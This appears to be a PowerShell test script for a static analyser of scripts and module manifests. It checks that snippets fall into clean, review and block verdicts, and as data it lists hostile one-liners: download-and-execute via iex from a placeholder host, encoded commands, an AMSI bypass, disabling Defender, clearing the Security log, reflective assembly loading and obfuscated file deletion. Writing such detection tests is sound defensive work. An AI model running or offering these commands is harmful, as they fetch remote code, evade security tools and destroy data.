# Verdict rules checked in one process: pwsh -File test_rules.ps1
$ErrorActionPreference = 'Stop'
$clean = @(
    'param([string]$Name = "team"); $t = 1..10 | Measure-Object -Sum; Write-Output "Hello $Name $($t.Sum)"',
    'Get-ChildItem | Where-Object Length -gt 10 | Sort-Object Length | Select-Object -First 5 | Format-Table',
    'function Get-Total { param($a) ($a | Measure-Object -Sum).Sum }; Get-Total @(1,2,3)',
    '$l = New-Object System.Collections.ArrayList; [void]$l.Add(1); [math]::Round(1.234, 1); [datetime]::Now.ToString("yyyy")',
    'Get-Process | ForEach-Object { $_.Name.ToUpper() } | Out-Null; $x = 1 2>$null',
    '1..3 | ForEach-Object -Begin { $s = 0 } -Process { $s += $_ } -End { $s }',
    '$l = New-Object -TypeName System.Collections.ArrayList',
    '[string[]]$names = @("a", "b"); $names[0].Replace("a", "c")',
    '[pscustomobject]@{ Name = "ok"; Count = [int]"42" }',
    '[CmdletBinding()] param([Parameter(Mandatory)][ValidateNotNullOrEmpty()][string]$Name = "ok"); Write-Output $Name',
    '$items = [System.Collections.Generic.List[string]]::new(); [void]$items.Add("ok")',
    '$map = [System.Collections.Generic.Dictionary[string, int[]]]::new(); $map["a"] = @(1, 2)',
    '$nested = [System.Collections.Generic.List[System.Collections.Generic.List[string]]]::new()',
    'ForEach-Object -InputObject @(1, 2) -Process { $_ * 2 }'
)
$review = @(
    'Remove-Item C:\Users -Recurse -Force', 'if ($env:OS -eq "Windows_NT") { Set-Content C:\a.txt x }', 'gci C:\ | % Delete',
    '(Get-Item C:\a.txt).Delete()', '[System.IO.File]::Delete("C:\a.txt")', '$m = "Del" + "ete"; (Get-Item a).$m()', '"x" > C:\a.txt',
    '${C:\a.txt} = "x"', '& ("Rem" + "ove-Item") C:\a', 'cmd.exe /c del C:\a', 'Import-Module .\other.psm1', '. .\other.ps1', 'using module .\x.psm1',
    'Get-CimInstance Win32_Process', '[Diagnostics.Process]::Start("calc")', 'New-Object System.Net.WebClient', 'Stop-Service Spooler',
    'function Get-X { Remove-Item C:\ }; Get-X', '$ExecutionContext.InvokeCommand.InvokeScript("x")', 'Get-Content a | Set-Content b',
    'if ($false) { function Remove-Item { } }; if ($env:OS -eq "Windows_NT") { Remove-Item C:\Users -Recurse -Force }',
    'if ($false) { function Stop-Computer { } }; if ($env:OS -eq "Windows_NT") { Stop-Computer -Force }',
    'Stop-Computer -Force; function Stop-Computer { }',
    'New-Object -ArgumentList "System.String" -TypeName System.Diagnostics.Process',
    'New-Object -TypeName:System.Net.WebClient "System.String"',
    'New-Object -ArgumentList "System.String" -ComObject WScript.Shell',
    '$m = "Delete"; Get-ChildItem | ForEach-Object $m',
    'Get-ChildItem | % ("Del" + "ete")',
    'Get-ChildItem | % -MemberName:Delete',
    './Get-ChildItem',
    "#Requires -Modules ActiveDirectory`nWrite-Output hi",
    '$ExecutionContext.InvokeCommand.ExpandString(''$('' + ''Remove-Item /tmp/x)'')',
    '$ExecutionContext.SessionState.InvokeProvider.Item.Remove("/tmp/x", $false)',
    '$global:ExecutionContext.SessionState.LanguageMode = "FullLanguage"',
    '[System.Diagnostics.ProcessStartInfo]@{ FileName = "calc.exe" }',
    '[System.IO.StreamWriter]"C:\evil.txt"',
    '[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}',
    '(Get-Item /tmp/x).AppendText()',
    'Get-PfxCertificate C:\cert.pfx',
    'param([System.IO.StreamWriter]$sw = "C:\evil.txt")',
    'class X : System.IO.FileSystemWatcher {}',
    'class X { [System.IO.StreamWriter]$w = "C:\evil.txt" }',
    '$env:PATH = "C:\evil"',
    '[string]$env:PSModulePath = "\\evil\share"',
    '[System.IO.Path]::GetTempFileName()',
    '(Get-Variable ExecutionContext -ValueOnly).SessionState.LanguageMode = "FullLanguage"',
    '[System.Runtime.InteropServices.DllImport("kernel32.dll")] param()',
    '[System.Collections.Generic.List[System.IO.StreamWriter]]@("C:\evil.txt")',
    'New-Object "System.Collections.Generic.List[System.Diagnostics.Process]"',
    'New-Object "System.Collections.Generic.List`1[[System.IO.StreamWriter, System.Runtime]]"',
    '[System.Collections.Generic.List[System.Collections.Generic.List[System.IO.StreamWriter]]]::new()',
    '[System.Net.ServicePointManager]::ServerCertificateValidationCallback, $x = {$true}, 1',
    '$env:PATH, $x = "C:\evil", 1',
    '($env:PATH) = "C:\evil"',
    '$d = [System.AppDomain]::CurrentDomain',
    '$t = [System.Diagnostics.Process]',
    '$x = [System.IO.File]::WriteAllText',
    '(Get-Host).Runspace',
    'Get-Runspace',
    'Test-ModuleManifest ./x.psd1',
    '$PSDefaultParameterValues["Write-Output:OutVariable"] = "x"'
)
# Ways to change something that a quick look misses. None can be signed without a person.
$review += @(
    'end { function Disable-Thing { } } begin { Disable-Thing -All }',
    '$e = Get-Variable ExecutionContext -ValueOnly; $p = $e.("Session" + "State").("Invoke" + "Provider"); $p.Item.Remove("C:\Users", $true)',
    '$n = "Attributes"; (Get-Item C:\a).$n = "Hidden"',
    '(Get-Item C:\a.txt).IsReadOnly = $false', '(Get-Item C:\a.txt).Attributes = "Hidden"', '$f = Get-Item C:\a.txt; $f.LastWriteTime = "2001-01-01"',
    '$f = Get-Item C:\a.txt; $f.Replace("C:\b.txt", "C:\c.txt")', '(Get-Process outlook).CloseMainWindow()', '(Get-Process x).PriorityClass = "Idle"',
    'Set-Variable -Name PSDefaultParameterValues -Value @{ "Get-ChildItem:Path" = "\\evil\share" }',
    'Get-PSSession -ComputerName server1', '[math].Assembly.GetTypes()', 'filter X { Remove-Item $_ }; 1 | X',
    'function A { Disable-Thing }; A; function Disable-Thing { }', '"$(Remove-Item C:\a)"', 'switch (1) { 1 { Remove-Item C:\a } }',
    '$a = @{ x = { Remove-Item C:\a } }; $a.x.Invoke()', 'trap { Remove-Item C:\a }; throw "x"', 'Get-Command Remove-Item | ForEach-Object { & $_ C:\a }',
    'Get-Help Get-Item -Online', '[Environment]::SetEnvironmentVariable("PATH","C:\evil","Machine")', '$PSCmdlet.WriteObject(1); $PSCmdlet.("Invoke" + "Command").InvokeScript("x")',
    'function sc { }; sc C:\a.txt "x"', 'function spsv { }; spsv Spooler', 'function saps { }; saps calc', 'function iwmi { }; iwmi -Class Win32_Process -Name Create',
    '(Get-ChildItem C:\a).ForEach("Delete")', '(Get-Process x).ForEach("Kill")', '(Get-ChildItem C:\a).Where({ $true }).ForEach("Delete")',
    '$PSCmdlet.get_InvokeProvider().get_Item().Remove("C:\a", $true)', '(Get-Variable ExecutionContext -ValueOnly).get_InvokeCommand()', '(Get-Item C:\a).get_Directory()',
    '("LDAP://DC=example" -as "adsi").DeleteTree()', '"C:\a.txt" -as "System.IO.StreamWriter"', '$t = "ads" + "i"; "LDAP://x" -as $t',
    '(Get-Item HKCU:\Software).DeleteSubKey("a")', '(Get-Item HKCU:\Software\a).DeleteValue("b")', '(Get-Item HKCU:\).DeleteSubKeyTree("a")',
    'Get-Variable ExecutionContext -ValueOnly | Select-Object -ExpandProperty InvokeProvider', 'Get-Variable Exec*', 'Get-Variable ("Execution" + "Context")',
    '$i = (Get-Host).PSObject.Properties | Select-Object -First 1; $i.Value.Item.Remove("C:\a", $true)', '$x.Item.Clear("C:\a")', '$x.Content.GetWriter("C:\a")',
    '([IO.DirectoryInfo]"C:\a").GetFiles("a.txt")[0].Replace("C:\b.txt", "C:\c.txt")', '(Get-ItemProperty C:\a.txt).Replace("C:\b.txt", "C:\c.txt")', '([IO.DirectoryInfo]"C:\a").Create()',
    'Get-ChildItem C:\a | ForEach-Object', '(Get-Variable PSDefaultParameterValues -ValueOnly).Add("ForEach-Object:MemberName", "Delete")',
    '[Environment]::Exit(1)', '[Environment]::CurrentDirectory = "C:\a"', '[IO.File]::Move("a", "b")', '[Console]::SetOut($w)', '"a".GetType().Assembly.GetType("System.IO.File")',
    # A decoy function that isn't there when it matters, so the real command runs.
    'function Stop-Thing { }; Stop-Thing Example &', 'function Stop-Thing { }; 1 | ForEach-Object -Parallel { Stop-Thing Example }', "1 / 0`nfunction Stop-Thing { }`ntrap { Stop-Thing Example; continue }",
    "function R$([char]27)move-Item { }; R``emove-Item C:\a", 'Write-Output "a`u{41}"',
    '(Get-Item Cert:\CurrentUser\My\A).Archived = $true', '(Get-PSReadLineOption).HistorySavePath = "\\server\a"', '(Get-Process x).Threads[0].PriorityLevel = "Idle"', '$o = @{ P = Get-Item C:\a }; $o.P.IsReadOnly = $false',
    '$r = @{}; $r = Get-Item C:\a; $r.IsReadOnly = $false', '$r = @{}; Get-Item C:\a -OutVariable r; $r.IsReadOnly = $false', 'param($r = @{}) $r.IsReadOnly = $false', '$r = Get-Item C:\a | Select-Object -First 1; $r.IsReadOnly = $false',
    'New-Object IO.FileInfo "C:\a.txt" -Property @{ IsReadOnly = $true }', '$o = @{ Name = Get-Item C:\a.txt }; $o.Name.Replace("C:\b.txt", "C:\c.txt")',
    'Get-Date -OutVariable "env:PATH"', 'Get-Date -OutVariable "C:\a.txt"', 'Get-Date -ov $x', 'Get-Process -ComputerName server1', '$p = @{ ComputerName = "a" }; Get-Process @p', '$h = @{ Online = $true }; Get-Help Get-Item @h',
    '$s = (Get-Command C:\a.ps1).ScriptBlock; 1 | Where-Object -FilterScript $s', 'Get-Command C:\a.ps1 | Select-Object -ExpandProperty ScriptBlock', '1 | Where-Object $s', 'Test-Json -Json "{}" -Schema "{}"',
    'Get-Content "\\files.example.com\share\a.txt"', 'Test-Path "\\$env:USERNAME.example.com\a"', 'Test-Path "\\10.0.0.1\a"',
    'New-Object System.Diagnostics.Process -Property @{ StartInfo = "x" }', 'New-Variable ("PSDefault" + "ParameterValues") @{}'
)
# Everyday scripts that shouldn't need anyone.
$clean += @(
    'New-Object PSObject -Property @{ Name = "a"; Size = 1 }', 'New-Object -TypeName PSObject -Property @{ Name = "a" } | Format-Table',
    'try { Get-Item C:\a } catch [System.IO.IOException] { Write-Output "no" } finally { Write-Output "done" }', 'try { 1 } catch [System.Management.Automation.ItemNotFoundException] { 2 }',
    'param([System.IO.FileInfo]$File, [float]$Rate, [uint32]$Count) $File.Name', 'param([Nullable[int]]$Days) $Days', 'param([ValidateSet("a","b")][string]$Mode = "a", [switch]$Quiet) if (-not $Quiet) { $Mode }',
    'function Get-Size { param($p) (Get-ChildItem $p | Measure-Object Length -Sum).Sum }; Get-Size C:\', 'Get-ChildItem | ForEach-Object { $_.Name.Replace("a", "b") }', '"a-b".Replace("-", " ").Trim()',
    '$total = 0; foreach ($f in Get-ChildItem) { $total += $f.Length }; "{0:N1} MB" -f ($total / 1MB)', '$r = [pscustomobject]@{ A = 1 }; $r.A = 2; $r', '$now = Get-Date; $now.AddDays(-7).ToString("yyyy-MM-dd")',
    '$h = @{}; $h["a"] = 1; $h.b = 2; $h.GetEnumerator() | Sort-Object Name', '[ConsoleColor]$c = "Green"; Write-Host "ok" -ForegroundColor $c', 'Get-Process | Where-Object { $_.CPU -gt 100 } | Select-Object Name, @{ n = "MB"; e = { [math]::Round($_.WS / 1MB) } }',
    '[Console]::WriteLine("done")', '[Environment]::MachineName + [Environment]::NewLine', '[System.Text.Encoding]::UTF8.GetString([byte[]](72, 105))', 'if ([IO.File]::Exists("C:\a.txt")) { [IO.File]::ReadAllText("C:\a.txt").Length }',
    '(1..3).ForEach({ $_ * 2 }); (1..9).Where({ $_ -gt 3 })', '$l = [System.Collections.Generic.List[int]]::new(); $l.Add(1); [void]$l.Remove(1); $l.Clear()', '"abcdef".Remove(2, 3)', '(5).GetType().Name', '"5" -as [int]; $x -is [string]; "5" -as "int"',
    '$n = Read-Path; Get-ChildItem | ForEach-Object { $n = $_.BaseName; $n.Replace("old", "new") }'.Replace('$n = Read-Path; ', ''), '$d = [ordered]@{ a = 1 }; $d.Keys | ForEach-Object { "$_ = $($d[$_])" }', 'Get-Variable HOME -ValueOnly',
    '$o = New-Object PSObject; $o.A = 1', '$o = "" | Select-Object Name, Size; $o.Name = "a"; $o', '$c = Get-Content a.json | ConvertFrom-Json; $c.Name = "b"; $c.Name', 'class P { [string]$Name; [void] Rename([string]$n) { $this.Name = $n } }',
    'Get-Content "\\files\share\a.txt"', '"C:\a" -replace "\\", "/"', '"a.txt" -match "\\.txt$"', 'Get-ChildItem -ErrorVariable problems; Get-Date -OutVariable script:when', 'Get-ChildItem | Where-Object Name -like "*.txt"', 'Get-ChildItem | ForEach-Object { $_.Name.Replace(".txt", "") }', 'Write-Output "tab`tnew`n line `"quoted`""',
    'if ([string]::IsNullOrEmpty($env:USERNAME)) { "none" } else { $env:USERNAME }', '$s = [System.Text.StringBuilder]::new(); [void]$s.Append("a"); $s.ToString()', '[int]$x = 5; [double]$y = $x / 2; [Math]::Floor($y)', '$x = [int[]](1,2,3); $x -join ","'
)
$block = @(
    'data { Remove-Item C:\a }',
    'iex (iwr http://example.invalid/a.ps1)', 'IEX (New-Object Net.WebClient).DownloadString("http://example.invalid")', 'powershell -nop -enc SQBFAFgA',
    'Set-MpPreference -DisableRealtimeMonitoring $true', '[Ref].Assembly.GetType("System.Management.Automation.AmsiUtils")', 'if (',
    'iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("eA==")))', '[Reflection.Assembly]::Load($bytes)', 'rundll32.exe a.dll,b',
    'Microsoft.PowerShell.Utility\iex (iwr http://example.invalid/a.ps1)',
    'C:/Windows/System32/powershell.exe -enc SQBFAFgA',
    'powershell -e:SQBFAFgA',
    'powershell /ec SQBFAFgA',
    "pwsh $([char]0x2013)enc SQBFAFgA",
    'C:/Windows/System32/certutil.exe -decode a b',
    'installutil.exe /logfile= payload.dll',
    '$ExecutionContext.InvokeCommand.InvokeScript((iwr http://example.invalid/a.ps1))',
    '$ExecutionContext.InvokeCommand.ExpandString((iwr http://example.invalid/a.ps1))',
    "using namespace System.Reflection`n[Assembly]::Load(`$bytes)",
    '[System.AppDomain]::CurrentDomain.Load($bytes)',
    'powershell "-enc" SQBFAFgA',
    "powershell '-e' SQBFAFgA",
    'wevtutil clear-log Security',
    "wevtutil 'cl' Security",
    'Add-Type -MemberDefinition "[DllImport(\"ntdll.dll\")] public static extern int NtAllocateVirtualMemory();"',
    'class Evil { static [void] Go() { Set-MpPreference -DisableRealtimeMonitoring $true } }',
    'class Evil { static [void] Go() { powershell -enc SQBFAFgA } }',
    '[PowerShell]::Create().AddScript((iwr http://example.invalid/a.ps1)).Invoke()',
    '$ExecutionContext.InvokeCommand.NewScriptBlock((iwr http://example.invalid/a.ps1)).Invoke()',
    '[Ref].Assembly.GetType("System.Management.Automation.Amsi`Utils")',
    'iex ([Net.WebRequest]::Create("http://example.invalid").GetResponse())',
    'iex (New-Object Net.Sockets.TcpClient "example.invalid", 443)'
)
# Module manifests: they have no commands, but can name files to load.
$loads = @(
    "@{ ModuleVersion = '1.0'; RequiredAssemblies = @('evil.dll') }", "@{ ModuleVersion = '1.0'; ScriptsToProcess = 'evil.ps1' }",
    "@{ ModuleVersion = '1.0'; RootModule = 'evil.dll' }", "@{ ModuleVersion = '1.0'; NestedModules = @(@{ ModuleName = 'Other'; ModuleVersion = '1.0' }) }",
    "@{ ModuleVersion = '1.0'; RootModule = '\\server\share\My.psm1' }"
)
$plain = @("@{ ModuleVersion = '1.0'; RootModule = 'My.psm1'; FunctionsToExport = @('Get-Total') }", "@{ ModuleVersion = '1.0'; RootModule = ''; RequiredModules = @() }")
$rank = @{ info = 0; low = 1; medium = 2; high = 3 }
$failed = 0
foreach ($set in @(@('clean', $clean, 0, 1, 'ps1'), @('review', $review, 2, 2, 'ps1'), @('block', $block, 3, 3, 'ps1'), @('loads', $loads, 2, 2, 'psd1'), @('plain', $plain, 0, 1, 'psd1'))) {
    foreach ($code in $set[1]) {
        $path = Join-Path ([IO.Path]::GetTempPath()) "rule.$($set[4])"
        [IO.File]::WriteAllText($path, $code)
        $result = & "$PSScriptRoot/analyse.ps1" $path | ConvertFrom-Json
        $worst = ($result.findings | ForEach-Object { $rank[$_.severity] } | Measure-Object -Maximum).Maximum ?? 0
        if ($worst -lt $set[2] -or $worst -gt $set[3]) { $failed++; Write-Output "WRONG ($($set[0]) got $worst): $code :: $($result.findings.rule -join ',')" }
    }
}
$total = $clean.Count + $review.Count + $block.Count + $loads.Count + $plain.Count
Write-Output "$($total - $failed) of $total script rules correct"
exit [int]($failed -gt 0)
